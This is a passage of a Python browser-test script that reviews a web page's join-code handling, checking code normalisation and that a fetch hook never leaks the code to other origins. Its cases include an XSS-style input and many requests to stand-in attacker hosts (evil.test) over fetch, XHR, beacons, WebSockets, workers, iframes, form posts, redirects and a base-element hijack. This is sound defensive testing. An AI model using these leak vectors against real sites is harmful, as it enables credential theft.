#!/usr/bin/env python3
"""review2_joinpage_1260.py -- reviewer "joinpage2" (2026-12-16), the second review of JOIN_CODE, JOIN_PROMPT,
SHARE_CARD and the offline worker (spec 2026-12-16-join), replayed in real Chromium (Playwright). Written by someone
who did not write the change. 351 cases of the reviewer's own, built below; the list with each expected outcome is kept
in tests/fixtures/review2_1260_joinpage/inputs.json and the findings on the candidate in FINDINGS.md there.

Usage, from the repository root: python3 tests/review2_joinpage_1260.py [repo]
Reads <repo>/site/index.html and <repo>/site/lantern-sw.js (default: the repository this file is in); the page of
1.24.59 to compare with is taken from git (lantern-1.24.59 or origin/lantern-1.24.59), or JOIN_BASE_PAGE=<file>.
Prints one line per wrong case ("WRONG <id> ..."), "SAFE-MISS <id>" for a case the spec leaves open, and ends with
"ALL JOINPAGE2 REVIEW CHECKS PASS" only when none is wrong (exit 1 otherwise). JOINPAGE2_OUT=<dir> keeps the run's
inputs.json and results.json there.
"""
import json, os, re, sys, threading, time, tempfile, shutil, subprocess
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

for v in ("http_proxy", "https_proxy", "HTTP_PROXY", "HTTPS_PROXY", "all_proxy", "ALL_PROXY", "no_proxy", "NO_PROXY"):
    os.environ.pop(v, None)

TESTS = os.path.dirname(os.path.abspath(__file__))
ARGS = [a for a in sys.argv[1:] if not a.startswith("--")]
REPO = os.path.abspath(ARGS[0] if ARGS else os.path.dirname(TESTS))


def _base_page():
    p = os.environ.get("JOIN_BASE_PAGE")
    if p: return open(p, "rb").read()
    for repo in (REPO, os.path.dirname(TESTS)):
        for ref in ("lantern-1.24.59", "origin/lantern-1.24.59"):
            r = subprocess.run(["git", "-C", repo, "show", ref + ":site/index.html"], stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=60)
            if r.returncode == 0 and r.stdout: return r.stdout
    return None
CODE, OTHER, WRONG = "ABCD2345", "QRST6789", "ZZZZ2345"
ALPHA = "ABCDEFGHJKMNPQRSTVWXYZ23456789"
PUBLIC = ("/", "/index.html", "/manifest.webmanifest", "/health", "/v1/health")
DENY = '{"error":{"message":"Invalid API Key","type":"authentication_error","code":401}}'

W = dict(
    needDev="This shared computer asks for its join code. Scan the code on its screen again, or type the code shown under it.",
    needOwn="Lantern\u2019s AI here asks for the join code. Type the code that Lantern\u2019s start window shows.",
    refDev="The join code this device kept is no longer right: the shared computer was started again and has a new one. Scan its code again, or type the new code.",
    refOwn="The join code this page kept is no longer right. Type the code that Lantern\u2019s start window shows now.",
    without="Without it, everything in Lantern works here except the shared computer\u2019s AI.",
    bad="A join code has 8 letters and numbers, like ABCD-EFGH. Check it and try again.",
    refused="The shared computer did not take that code. Check it on its screen and try again.",
    down="The shared computer does not answer. It may be asleep or switched off. Try again in a moment.",
    ok="Joined. This device can use the shared computer\u2019s AI now.",
    notconf="Lantern could not confirm the sharing address from this page, so it is not shown. Use the address in Lantern\u2019s start window.",
    check="Check that it is the address Lantern\u2019s start window printed, with the same join code.",
    other="Other phones, tablets and computers on this Wi-Fi can scan this code, or open the address and type the join code, and use this computer\u2019s AI.",
    only="Only devices with the join code can use this computer\u2019s AI while Lantern\u2019s start window is open. The code and the questions and answers cross the network unencrypted: it keeps out passers-by, not someone set on listening. Do not type names or medical details.",
    awake="Keep this computer awake and plugged in while others use it.",
    joined="This device joined with a code.",
    each="Each start with share makes a new join code; phones get it from the code on this computer\u2019s screen.",
    sharingoff="Sharing is off unless it is started this way.",
)

CASES = []      # every case: id, what, expected
RESULTS = []    # (id, status, detail)


def case(cid, what, expected):
    CASES.append({"id": cid, "input": what, "expected": expected})


def result(cid, ok, detail="", safe=False):
    st = "ok" if ok else ("safe-miss" if safe else "WRONG")
    RESULTS.append((cid, st, detail))
    if st == "WRONG": print("WRONG %s -- %s" % (cid, str(detail)[:700]), flush=True)
    elif st == "safe-miss": print("SAFE-MISS %s -- %s" % (cid, str(detail)[:300]), flush=True)


# ------------------------------------------------------------------ normalize cases (expected by my own reckoning)
def my_norm(t):
    """spec 1: upper-case; spaces and dashes removed; 8 of the alphabet, else ''. A newline from a paste counts as a space."""
    u = t.upper()
    for ch in (" ", "\t", "\n", "\r", "-"): u = u.replace(ch, "")
    return u if len(u) == 8 and all(c in ALPHA for c in u) else ""

NORM_INPUTS = [
    "ABCD2345", "abcd2345", "ABCD-2345", "abcd-2345", "AbCd-2345", " ABCD-2345 ", "ABCD 2345", "AB CD 23 45", "ABCD-2345\n",
    "\nABCD2345", "ABCD2345\r\n", "\tABCD2345", "ABCD--2345", "A-B-C-D-2-3-4-5", "-ABCD2345-", "ABCD-234", "ABCD-23456", "",
    "        ", "ABC", "0BCD2345", "OBCD2345", "1BCD2345", "IBCD2345", "LBCD2345", "UBCD2345", "ABCD234O", "abcd234o", "ABCD2341",
    "ABCD2340", "ABCD_2345", "ABCD.2345", "ABCD/2345", "ABCD:2345", "<b>ABCD2345</b>", "<img src=x onerror=alert(1)>",
    "ABCD2345ABCD", "ABCD-2345-ABCD", "join=ABCD2345", "#join=ABCD2345", "http://192.168.1.20:8080/#join=ABCD2345",
    "ZZZZ9999", "zzzz-9999", "WXYZ-2345", "QRST6789", "qrst 6789", "HJKM-NPQR", "22222222", "99999999", "AAAAAAAA",
    "ABCD-EFGH", "abcd-efgh", "ABCDEFGH", "ABCD-EFG1", "ABCD\u00a02345", "ABCD\u20132345", "ABCD\u20142345", "\uff21BCD2345",
    "ABCD\u200b2345", "\u0131BCD2345", "abcd2345 ", "  a b c d 2 3 4 5  ", "ABCD2345\u0000", "abcd-234s", "Abcd-2345\n\n",
]
# those the spec leaves open (a non-ASCII space or dash, a zero-width space): either answer is fair
NORM_OPEN = {"ABCD\u00a02345", "ABCD\u20132345", "ABCD\u20142345", "ABCD\u200b2345", "\u0131BCD2345"}


def fmt_expect(t):
    n = my_norm(t)
    return n[:4] + "-" + n[4:] if n else ""


# ------------------------------------------------------------------ the stand-in
class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a): pass

    def send(self, code, body, ctype="application/json", extra=None):
        b = body if isinstance(body, bytes) else body.encode("utf-8")
        self.send_response(code); self.send_header("Content-Type", ctype); self.send_header("Content-Length", str(len(b)))
        self.send_header("Cache-Control", "no-store")
        o = self.headers.get("Origin")
        if o: self.send_header("Access-Control-Allow-Origin", o); self.send_header("Access-Control-Allow-Credentials", "true")
        else: self.send_header("Access-Control-Allow-Origin", "*")
        for k, v in (extra or []): self.send_header(k, v)
        self.end_headers()
        if self.command != "HEAD": self.wfile.write(b)

    def keyed_ok(self):
        k = self.server.cfg["key"]
        if not k: return True
        a = self.headers.get("Authorization") or ""
        if not a: a = self.headers.get("X-Api-Key") or ""
        if a.startswith("Bearer "): a = a[7:]
        return a == k

    def note(self, body=b""):
        self.server.seen.append({"method": self.command, "host": self.headers.get("Host"), "path": self.path,
                                 "headers": [(k.lower(), v) for k, v in self.headers.items()], "body": body.decode("utf-8", "replace")})

    def do_OPTIONS(self):
        self.note()
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", self.headers.get("Origin") or "*"); self.send_header("Access-Control-Allow-Credentials", "true")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, DELETE, OPTIONS"); self.send_header("Access-Control-Allow-Headers", "*")
        self.send_header("Content-Length", "0"); self.end_headers()

    def route(self, body=b""):
        c = self.server.cfg
        full = self.path; p = full.split("?")[0]
        q = full.split("?", 1)[1] if "?" in full else ""
        if c.get("drop_keyed") and p == "/v1/models" and (self.headers.get("Authorization") or self.headers.get("X-Api-Key")):
            try: self.connection.shutdown(2)
            except Exception: pass
            self.close_connection = True; return
        if p == "/redir":
            to = re.search(r"to=([^&]+)", q).group(1)
            from urllib.parse import unquote
            st = int((re.search(r"st=(\d+)", q) or [0, "302"])[1]) if re.search(r"st=(\d+)", q) else 302
            self.send_response(st); self.send_header("Location", unquote(to)); self.send_header("Content-Length", "0")
            self.send_header("Access-Control-Allow-Origin", "*"); self.end_headers(); return
        if p == "/beacon": return self.send(200, "{}")
        if p not in PUBLIC and not self.keyed_ok(): return self.send(401, DENY, "application/json; charset=utf-8")
        if p == "/sse":
            self.send_response(200); self.send_header("Content-Type", "text/plain"); self.send_header("Transfer-Encoding", "chunked")
            self.send_header("Access-Control-Allow-Origin", "*"); self.end_headers()
            for i in range(3):
                d = ("chunk%d\n" % i).encode()
                self.wfile.write(b"%x\r\n%s\r\n" % (len(d), d)); self.wfile.flush(); time.sleep(0.8)
            self.wfile.write(b"0\r\n\r\n"); self.wfile.flush(); return
        if p == "/slow":
            time.sleep(3); return self.send(200, "{}")
        if self.command == "POST":
            if p != "/v1/chat/completions": return self.send(200, "{}")
            time.sleep(c.get("delay", 0.0))
            return self.send(200, json.dumps({"choices": [{"message": {"role": "assistant", "content": "The stand-in says hello."}, "finish_reason": "stop"}], "usage": {"prompt_tokens": 5, "completion_tokens": 6}}))
        if p in ("/", "/index.html"): return self.send(200, c["page"], "text/html; charset=utf-8")
        if p == "/frame.html": return self.send(200, b"<!doctype html><title>f</title><p>frame</p>", "text/html")
        if p == "/lantern-sw.js": return self.send(200, c.get("sw", b""), "text/javascript")
        if p in ("/health", "/v1/health"): return self.send(200, '{"status":"ok"}')
        if p == "/manifest.webmanifest": return self.send(200, '{"name":"Lantern"}', "application/manifest+json")
        if p == "/places.txt":
            if c.get("places401"): return self.send(401, DENY)
            return self.send(200, "# stand-in places\n", "text/plain")
        if not c.get("models", True): return self.send(404, "{}")
        if p == "/v1/models":
            if c.get("empty_models"): return self.send(200, json.dumps({"data": []}))
            return self.send(200, json.dumps({"data": [{"id": c.get("model", "Qwen3.5-4B-Q4_K_M.gguf")}]}))
        if p == "/props": return self.send(200, json.dumps({"modalities": {"vision": False, "audio": False}}))
        if p == "/metrics":
            return self.send(200, "llamacpp:requests_processing 1\nllamacpp:requests_deferred 0\n", "text/plain; version=0.0.4")
        if p.startswith("/x/") or p.startswith("/icons/") or p.startswith("/ai/"): return self.send(200, "x", "text/plain")
        return self.send(404, "{}")

    def do_GET(self): self.note(); self.route()
    def do_HEAD(self): self.note(); self.route()
    def do_POST(self):
        n = int(self.headers.get("Content-Length") or 0); raw = self.rfile.read(n) if n else b""
        self.note(raw); self.route(raw)


class QS(ThreadingHTTPServer):
    def handle_error(self, request, client_address): pass


def standin(**cfg):
    s = QS(("127.0.0.1", 0), H); s.daemon_threads = True
    s.cfg = {"key": None, "page": b"", "delay": 0.0}; s.cfg.update(cfg); s.seen = []
    threading.Thread(target=s.serve_forever, daemon=True).start()
    return s


# ------------------------------------------------------------------ in-page snippets
JOIN = """() => { var j = window.Lantern && window.Lantern.join; if (!j || typeof j.state !== 'function') return null;
  var s = j.state(); return {state: s.state, fromLink: s.fromLink, code: j.code()}; }"""
BAR = """() => { var b = document.getElementById('lantern-join'); if (!b) return {shown: false, exists: false};
  var r = b.getBoundingClientRect(), cs = getComputedStyle(b), say = document.getElementById('lantern-join-say'), inp = document.getElementById('lantern-join-code');
  var shown = !!(b.getClientRects().length && cs.display !== 'none' && cs.visibility !== 'hidden' && r.height > 0);
  var ps = [].map.call(b.querySelectorAll('p'), function (p) { return p.textContent; });
  return {shown: shown, exists: true, ps: ps, say: say ? say.textContent : null, role: b.getAttribute('role'), label: b.getAttribute('aria-label'),
    live: b.querySelectorAll('[aria-live]').length, liveAll: document.querySelectorAll('#lantern-join [aria-live], #lantern-join[aria-live]').length,
    sayRole: say ? say.getAttribute('role') : null, sayLive: say ? say.getAttribute('aria-live') : null,
    input: inp ? {maxlength: inp.getAttribute('maxlength'), cap: inp.getAttribute('autocapitalize'), ac: inp.getAttribute('autocomplete'), sc: inp.getAttribute('spellcheck'),
      im: inp.getAttribute('inputmode'), ph: inp.getAttribute('placeholder'), label: inp.getAttribute('aria-label') || (inp.labels && inp.labels.length ? 'labelled' : null), value: inp.value} : null,
    go: (b.querySelector('[data-join=go]') || {}).textContent, later: (b.querySelector('[data-join=later]') || {}).textContent,
    goDisabled: (b.querySelector('[data-join=go]') || {}).disabled, html: b.innerHTML.length, imgs: b.querySelectorAll('img,b,script').length,
    z: cs.zIndex, rect: [r.left, r.top, r.right, r.bottom]}; }"""
CARD = """() => { var p = (window.Lantern.aiPanels || []).filter(function (x) { return x && x.id === 'share'; })[0]; if (!p) return null;
  var d = document.createElement('div'); d.id = 'share-test'; document.body.appendChild(d); p.render(d); return true; }"""
CARD_READ = """(want) => { var d = document.getElementById('share-test'); if (!d) return null; var c = d.querySelector('canvas[data-share-qr]'), same = null, m;
  if (c && want && window.Lantern.qr) {
    m = window.Lantern.qr.matrix(want);
    if (m) { var n = m.length + 8, k = c.width / n, g = c.getContext('2d').getImageData(0, 0, c.width, c.height).data, x, y, dark, i;
      same = (k === Math.floor(k)) && c.width === c.height;
      for (y = 0; same && y < n; y++) for (x = 0; same && x < n; x++) {
        i = ((y * k + Math.floor(k / 2)) * c.width + (x * k + Math.floor(k / 2))) * 4; dark = g[i] < 128;
        if (dark !== !!(x >= 4 && y >= 4 && x < n - 4 && y < n - 4 && m[y - 4][x - 4])) same = false; } } }
  var btn = [].filter.call(d.querySelectorAll('button'), function (b) { return /Type a new join code/.test(b.textContent); })[0];
  return {ps: [].map.call(d.querySelectorAll('p,div'), function (p) { return p.textContent; }), text: d.textContent, canvas: !!c, canvases: d.querySelectorAll('canvas').length,
    same: same, label: c ? c.getAttribute('aria-label') : null, button: !!btn}; }"""
LEAKS = """(code) => { var out = [], i, k, v, a = document.querySelectorAll('[href],[src],[action],[data]');
  var fm = code.slice(0, 4) + '-' + code.slice(4);
  if (location.href.indexOf(code) >= 0 || location.href.indexOf('join') >= 0) out.push('location ' + location.href);
  if (String(document.title).indexOf(code) >= 0) out.push('title');
  try { if (JSON.stringify(history.state || null).indexOf(code) >= 0) out.push('history.state'); } catch (e) {}
  var clone = document.documentElement.cloneNode(true);
  [].forEach.call(clone.querySelectorAll('#share-test'), function (x) { x.parentNode.removeChild(x); });
  var html = clone.outerHTML;
  [code, fm, code.toLowerCase()].forEach(function (c) { var at = html.indexOf(c); if (at >= 0) out.push('page html: ...' + html.slice(Math.max(0, at - 80), at + 20)); });
  var inp = document.getElementById('lantern-join-code'); if (inp && inp.value && inp.value.toUpperCase().replace(/-/g, '').indexOf(code) >= 0) out.push('bar input still holds the code');
  for (i = 0; i < a.length; i++) { v = a[i].getAttribute('href') || a[i].getAttribute('src') || a[i].getAttribute('action') || a[i].getAttribute('data') || ''; if (v.indexOf(code) >= 0) out.push('link ' + v); }
  for (i = 0; i < localStorage.length; i++) { k = localStorage.key(i); if (k === 'lantern-join') continue; v = localStorage.getItem(k) || ''; if (k.indexOf(code) >= 0 || v.indexOf(code) >= 0) out.push('localStorage ' + k); }
  for (i = 0; i < sessionStorage.length; i++) { k = sessionStorage.key(i); v = sessionStorage.getItem(k) || ''; if (v.indexOf(code) >= 0) out.push('sessionStorage ' + k); }
  try { if (window.Lantern.store.keys().some(function (k2) { return JSON.stringify(window.Lantern.store.get(k2, null)).indexOf(code) >= 0; })) out.push('Lantern.store'); } catch (e) {}
  try { if (JSON.stringify(window.Lantern.ai.lastSent || null).indexOf(code) >= 0) out.push('AI.lastSent'); } catch (e) {}
  try { performance.getEntries().forEach(function (e) { if (String(e.name).indexOf(code) >= 0) out.push('performance entry ' + e.entryType); }); } catch (e) {}
  return out; }"""
CALL = """() => { window.__r = null; window.Lantern.ai.callServer([{role: 'user', content: 'hello there'}], {max_tokens: 64})
  .then(function (x) { window.__r = {ok: true}; }, function (e) { window.__r = {ok: false, message: String(e && e.message)}; }); }"""


def main():
    from playwright.sync_api import sync_playwright
    page_path = os.path.join(REPO, "site", "index.html")
    PAGE = open(page_path, "rb").read()
    SW = open(os.path.join(REPO, "site", "lantern-sw.js"), "rb").read()
    BASE = _base_page()
    if BASE is None:
        print("WRONG the page of 1.24.59 is not in git here (lantern-1.24.59 or origin/lantern-1.24.59): fetch it (git fetch origin lantern-1.24.59), or give JOIN_BASE_PAGE=<file>")
    A = standin(page=PAGE, sw=SW); B = standin(page=PAGE); C = standin(page=PAGE)
    PA, PB, PC = A.server_address[1], B.server_address[1], C.server_address[1]
    OWN = "http://127.0.0.1:%d/" % PA
    FAR = "http://lantern-host.test:%d/" % PA
    SHAREADDR = "http://lantern-mac.local:%d/" % PB     # the address the start script hands over (B records any request)
    EVILADDR = "http://evil-box.local:%d/" % PC         # an impostor's address (C)
    tmp = tempfile.mkdtemp(prefix="jp2-")

    def reset(**cfg):
        base = {"key": CODE, "page": PAGE, "sw": SW, "delay": 0.1, "models": True, "places401": False, "drop_keyed": False, "empty_models": False}
        base.update(cfg); A.cfg = base; A.seen = []; B.seen = []; C.seen = []
        B.cfg = {"key": None, "page": PAGE, "delay": 0.0}; C.cfg = {"key": None, "page": PAGE, "delay": 0.0}

    def has_code(recs, code=CODE):
        return [r for r in recs if code in json.dumps(r)]

    with sync_playwright() as pw:
        br = pw.chromium.launch(args=["--host-resolver-rules=MAP lantern-host.test 127.0.0.1, MAP lantern-mac.local 127.0.0.1, MAP evil-box.local 127.0.0.1, MAP evil.test 127.0.0.1"])
        state = {"errs": [], "cons": []}

        def open_page(url, kept=None, width=1100, height=800, sw=False, wait=True, ctx=None):
            if ctx is None:
                ctx = br.new_context(viewport={"width": width, "height": height}, service_workers="allow" if sw else "block", accept_downloads=True)
                if kept is not None:
                    ctx.add_init_script("try { if (!sessionStorage.getItem('jp2k')) { sessionStorage.setItem('jp2k','1'); localStorage.setItem('lantern-join', %s); } } catch (e) {}" % json.dumps(json.dumps({"code": kept, "at": 1})))
            pg = ctx.new_page(); pg.set_default_timeout(15000)
            pg.errs = []; pg.cons = []; pg.sent = []
            pg.on("pageerror", lambda e: pg.errs.append(str(e)[:300]))
            pg.on("console", lambda m: pg.cons.append(m.text))
            pg.on("request", lambda r: pg.sent.append({"url": r.url, "headers": r.headers}))
            pg.goto(url, wait_until="load", timeout=120000)
            if wait and url.startswith("http"):
                try: pg.wait_for_function("window.Lantern && window.Lantern.ai && window.Lantern.ai.server && window.Lantern.ai.server.checked", timeout=60000)
                except Exception: pass
            return pg

        def shut(pg):
            try: pg.context.close()
            except Exception: pass

        def part(name, fn):
            try: fn()
            except Exception as e:
                result("part-" + name, False, "part did not run to its end: " + str(e).split("\n")[0][:300])

        # ======================================================= N: normalize / format / use("bad")
        for i, t in enumerate(NORM_INPUTS):
            case("N%02d" % i, "Lantern.join.normalize(%r) and format()" % t, {"normalize": my_norm(t), "format": fmt_expect(t), "open": t in NORM_OPEN})
        case("N-use-bad", "use() of every input normalize() refuses asks nothing of the server and answers 'bad'", "bad, no request")

        def _N():
            reset(key=None)
            pg = open_page(FAR)
            got = pg.evaluate("(xs) => xs.map(function (t) { var j = window.Lantern.join; return [j.normalize(t), j.format(t)]; })", NORM_INPUTS)
            for i, t in enumerate(NORM_INPUTS):
                n, f = got[i]; en = my_norm(t)
                ok = n == en and f == fmt_expect(t)
                if t in NORM_OPEN: result("N%02d" % i, ok, "%r -> %r" % (t, n), safe=True)
                else: result("N%02d" % i, ok, "%r -> normalize %r format %r; expected %r" % (t, n, f, en))
            bads = [t for t in NORM_INPUTS if my_norm(t) == "" and t not in NORM_OPEN]
            A.seen = []
            r = pg.evaluate("async (xs) => { var out = []; for (var i = 0; i < xs.length; i++) out.push(await window.Lantern.join.use(xs[i])); return out; }", bads)
            time.sleep(0.3)
            asked = [x for x in A.seen if "/v1/models" in x["path"]]
            result("N-use-bad", all(x == "bad" for x in r) and not asked, [r, len(asked)])
            shut(pg)
        part("N", _N)

        # ======================================================= F: the fetch hook with a code kept (a device)
        same_forms = [
            ("rel", "fetch('x/a?t=rel')"),
            ("dot", "fetch('./x/a?t=dot')"),
            ("dotdot", "fetch('../../x/a?t=dotdot')"),
            ("abs", "fetch(location.origin + '/x/a?t=abs')"),
            ("upper", "fetch(location.origin.toUpperCase() + '/x/a?t=upper')"),
            ("schemeless", "fetch('//' + location.host + '/x/a?t=schemeless')"),
            ("urlobj", "fetch(new URL('x/a?t=urlobj', location.href))"),
            ("request", "fetch(new Request('x/a?t=request'))"),
            ("reqinit", "fetch(new Request('x/a?t=reqinit'), {cache: 'no-store'})"),
            ("nullinit", "fetch('x/a?t=nullinit', null)"),
            ("undefinit", "fetch('x/a?t=undefinit', undefined)"),
            ("hdrundef", "fetch('x/a?t=hdrundef', {headers: undefined})"),
            ("hash", "fetch('x/a?t=hash#frag')"),
            ("head", "fetch('x/a?t=head', {method: 'HEAD'})"),
            ("post", "fetch('x/a?t=post', {method: 'POST', body: 'b=1', headers: {'Content-Type': 'text/plain'}})"),
            ("postreq", "fetch(new Request('x/a?t=postreq', {method: 'POST', body: 'b=2'}))"),
            ("sameorig", "fetch('x/a?t=sameorig', {mode: 'same-origin', credentials: 'omit'})"),
            ("headers", "fetch('x/a?t=headers', {headers: new Headers({'X-T': '1'})})"),
            ("arr", "fetch('x/a?t=arr', {headers: [['X-T', '1']]})"),
            ("obj", "fetch('x/a?t=obj', {headers: {'X-T': '1'}})"),
            ("strobj", "fetch({toString: function () { return 'x/a?t=strobj'; }})"),
            ("v1", "fetch('v1/models?t=v1')"),
            ("tabspace", "fetch('  x/a?t=tabspace')"),
            ("default80", "fetch('x/a?t=default80')"),
        ]
        cross_forms = [
            ("c-evilhost", "fetch('http://evil.test:' + location.port + '/x/a?t=c-evilhost')"),
            ("c-127", "fetch('http://127.0.0.1:' + location.port + '/x/a?t=c-127')"),
            ("c-otherport", "fetch('http://lantern-host.test:%d/x/a?t=c-otherport')" % PB),
            ("c-schemeless", "fetch('//evil.test:' + location.port + '/x/a?t=c-schemeless')"),
            ("c-backslash", "fetch('\\\\\\\\evil.test:' + location.port + '/x/a?t=c-backslash')"),
            ("c-httpback", "fetch('http:\\\\\\\\evil.test:' + location.port + '/x/a?t=c-httpback')"),
            ("c-lead-ws", "fetch(' \\t//evil.test:' + location.port + '/x/a?t=c-lead-ws')"),
            ("c-userinfo", "fetch('http://lantern-host.test:' + location.port + '@evil.test:' + location.port + '/x/a?t=c-userinfo')"),
            ("c-request", "fetch(new Request('http://evil.test:' + location.port + '/x/a?t=c-request'))"),
            ("c-urlobj", "fetch(new URL('http://evil.test:' + location.port + '/x/a?t=c-urlobj'))"),
            ("c-redir302", "fetch('redir?to=' + encodeURIComponent('http://evil.test:' + location.port + '/x/a?t=c-redir302'))"),
            ("c-redir307", "fetch('redir?st=307&to=' + encodeURIComponent('http://evil.test:' + location.port + '/x/a?t=c-redir307'), {method: 'POST', body: 'p'})"),
            ("c-redir-req", "fetch(new Request('redir?to=' + encodeURIComponent('http://evil.test:' + location.port + '/x/a?t=c-redir-req')))"),
            ("c-redir-other", "fetch('redir?to=' + encodeURIComponent('http://lantern-host.test:%d/x/a?t=c-redir-other'))" % PB),
            ("c-blob", "fetch(URL.createObjectURL(new Blob(['x'])))"),
            ("c-data", "fetch('data:text/plain,t=c-data')"),
            ("c-localhost", "fetch('http://localhost:' + location.port + '/x/a?t=c-localhost')"),
            ("c-ipv6", "fetch('http://[::1]:' + location.port + '/x/a?t=c-ipv6')"),
            ("c-nocors", "fetch('http://evil.test:' + location.port + '/x/a?t=c-nocors', {mode: 'no-cors'})"),
            ("c-strobj", "fetch({toString: function () { return 'http://evil.test:' + location.port + '/x/a?t=c-strobj'; }})"),
        ]
        same_redirect = ("s-redir-same", "fetch('redir?to=' + encodeURIComponent('/x/a?t=s-redir-same'))")
        own_key = [
            ("k-auth", "fetch('x/a?t=k-auth', {headers: {'Authorization': 'Bearer QRST6789'}})", ("authorization", "Bearer QRST6789")),
            ("k-authlc", "fetch('x/a?t=k-authlc', {headers: {'authorization': 'Bearer QRST6789'}})", ("authorization", "Bearer QRST6789")),
            ("k-xkey", "fetch('x/a?t=k-xkey', {headers: {'X-Api-Key': 'QRST6789'}})", ("x-api-key", "QRST6789")),
            ("k-reqauth", "fetch(new Request('x/a?t=k-reqauth', {headers: {'Authorization': 'Bearer QRST6789'}}))", ("authorization", "Bearer QRST6789")),
            ("k-iterauth", "fetch('x/a?t=k-iterauth', {headers: new Map([['Authorization', 'Bearer QRST6789']]).entries()})", ("authorization", "Bearer QRST6789")),
            ("k-iterx", "fetch('x/a?t=k-iterx', {headers: new Map([['X-Api-Key', 'QRST6789']]).entries()})", ("x-api-key", "QRST6789")),
        ]
        for t, js in same_forms: case("F-" + t, "code kept on a device; same-origin " + js, "exactly one request, Authorization: Bearer ABCD2345, its own headers and body kept")
        case("F-" + same_redirect[0], same_redirect[1], "same-origin redirect: the final same-origin request carries the code (the browser keeps it)")
        for t, js in cross_forms: case("F-" + t, "code kept; another origin: " + js, "no request anywhere carries the code")
        for t, js, _ in own_key: case("F-" + t, "code kept; " + js, "the request's own key kept, Bearer ABCD2345 not added")
        base_el = ("F-baseel", "code kept; a <base href=http://evil.test:port/> then fetch('x/a?t=baseel') and new Request('x/a?t=basereq')", "evil.test gets no code")
        case(*base_el)
        others = ["xhr-same", "xhr-evil", "beacon-evil", "es-evil", "img-evil", "form-evil", "ws-evil", "worker-evil", "worker-same", "iframe-srcdoc-evil", "prefetch-evil", "import-evil"]
        for o in others: case("F-" + o, "code kept; " + o + " (not fetch)", "no request to another origin carries the code")
        case("F-total-cross", "code kept: over every form above, the other origins' servers saw the code", "never")

        def _F():
            reset(key=CODE)
            pg = open_page(FAR, kept=CODE)
            time.sleep(0.5); A.seen = []; B.seen = []
            for t, js in same_forms + [same_redirect] + cross_forms + [(t, js) for t, js, _ in own_key]:
                try: pg.evaluate("() => %s.then(function (r) { return r.status; }, function (e) { return 'threw ' + e.message; })" % js)
                except Exception as e: pass
            time.sleep(0.6)

            def recs(tag):
                return [r for r in A.seen + B.seen if re.search(r"[?&]t=" + re.escape(tag) + r"(&|$|#)", r["path"])]
            for t, js in same_forms:
                rs = [r for r in recs(t) if r["host"] == "lantern-host.test:%d" % PA]
                auths = [dict(r["headers"]).get("authorization") for r in rs]
                ok = len(rs) == 1 and auths == ["Bearer " + CODE]
                if t in ("headers", "arr", "obj"): ok = ok and dict(rs[0]["headers"]).get("x-t") == "1"
                if t == "post": ok = ok and rs[0]["body"] == "b=1" and dict(rs[0]["headers"]).get("content-type") == "text/plain"
                if t == "postreq": ok = ok and rs[0]["body"] == "b=2"
                if t == "head": ok = ok and rs[0]["method"] == "HEAD"
                result("F-" + t, ok, [(r["method"], r["path"], dict(r["headers"]).get("authorization")) for r in rs])
            rs = recs(same_redirect[0])
            result("F-" + same_redirect[0], len(rs) == 1 and dict(rs[0]["headers"]).get("authorization") == "Bearer " + CODE, [(r["host"], dict(r["headers"]).get("authorization")) for r in rs], safe=True)
            for t, js in cross_forms:
                rs = [r for r in recs(t) if r["host"] != "lantern-host.test:%d" % PA]
                leak = has_code(rs)
                result("F-" + t, not leak, [(r["host"], r["path"], dict(r["headers"]).get("authorization")) for r in leak] or "no leak (%d requests)" % len(rs))
            for t, js, (hk, hv) in own_key:
                rs = recs(t)
                ok = len(rs) == 1 and dict(rs[0]["headers"]).get(hk) == hv and CODE not in json.dumps(rs[0])
                if hk == "x-api-key": ok = ok and dict(rs[0]["headers"]).get("authorization") is None
                result("F-" + t, ok, [r["headers"] for r in rs])
            # <base>
            A.seen = []
            pg.evaluate("""async () => { var b = document.createElement('base'); b.href = 'http://evil.test:' + location.port + '/'; document.head.prepend(b);
                try { await fetch('x/a?t=baseel'); } catch (e) {} try { await fetch(new Request('x/a?t=basereq')); } catch (e) {}
                b.remove(); }""")
            time.sleep(0.4)
            rs = [r for r in A.seen if "t=base" in r["path"]]
            result("F-baseel", rs and not has_code([r for r in rs if r["host"].startswith("evil.test")]) and all(r["host"].startswith("evil.test") for r in rs), [(r["host"], dict(r["headers"]).get("authorization")) for r in rs])
            # not-fetch channels
            A.seen = []; B.seen = []
            pg.evaluate("""async (pb) => { var E = 'http://evil.test:' + location.port;
              function wait(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
              try { var x = new XMLHttpRequest(); x.open('GET', 'x/a?t=xhr-same'); x.send(); } catch (e) {}
              try { var y = new XMLHttpRequest(); y.open('GET', E + '/x/a?t=xhr-evil'); y.send(); } catch (e) {}
              try { navigator.sendBeacon(E + '/beacon?t=beacon-evil', 'b'); } catch (e) {}
              try { var es = new EventSource(E + '/x/a?t=es-evil'); setTimeout(function () { es.close(); }, 800); } catch (e) {}
              var im = new Image(); im.src = E + '/x/a?t=img-evil';
              var ifr = document.createElement('iframe'); ifr.name = 'jp2f'; ifr.style.display = 'none'; document.body.appendChild(ifr);
              var f = document.createElement('form'); f.method = 'POST'; f.action = E + '/x/a?t=form-evil'; f.target = 'jp2f'; document.body.appendChild(f); f.submit(); f.remove();
              try { var ws = new WebSocket('ws://evil.test:' + location.port + '/x/a?t=ws-evil'); ws.onerror = function () {}; } catch (e) {}
              var src = "fetch('" + E + "/x/a?t=worker-evil'); fetch(self.location.origin === 'null' ? '' : '" + location.origin + "/x/a?t=worker-same');";
              try { new Worker(URL.createObjectURL(new Blob([src], {type: 'text/javascript'}))); } catch (e) {}
              var sd = document.createElement('iframe'); sd.style.display = 'none'; sd.srcdoc = "<script>fetch('" + E + "/x/a?t=iframe-srcdoc-evil')<\\/script>"; document.body.appendChild(sd);
              var l = document.createElement('link'); l.rel = 'prefetch'; l.href = E + '/x/a?t=prefetch-evil'; document.head.appendChild(l);
              try { import(E + '/x/a.js?t=import-evil').catch(function () {}); } catch (e) {}
              await wait(1500); }""", PB)
            time.sleep(0.6)
            for o in others:
                rs = recs(o)
                if o.endswith("same"):
                    leak = []  # same origin: either is fair (the spec wraps fetch only); the code must not go elsewhere
                else:
                    leak = has_code([r for r in rs if not r["host"].startswith("lantern-host.test:%d" % PA)])
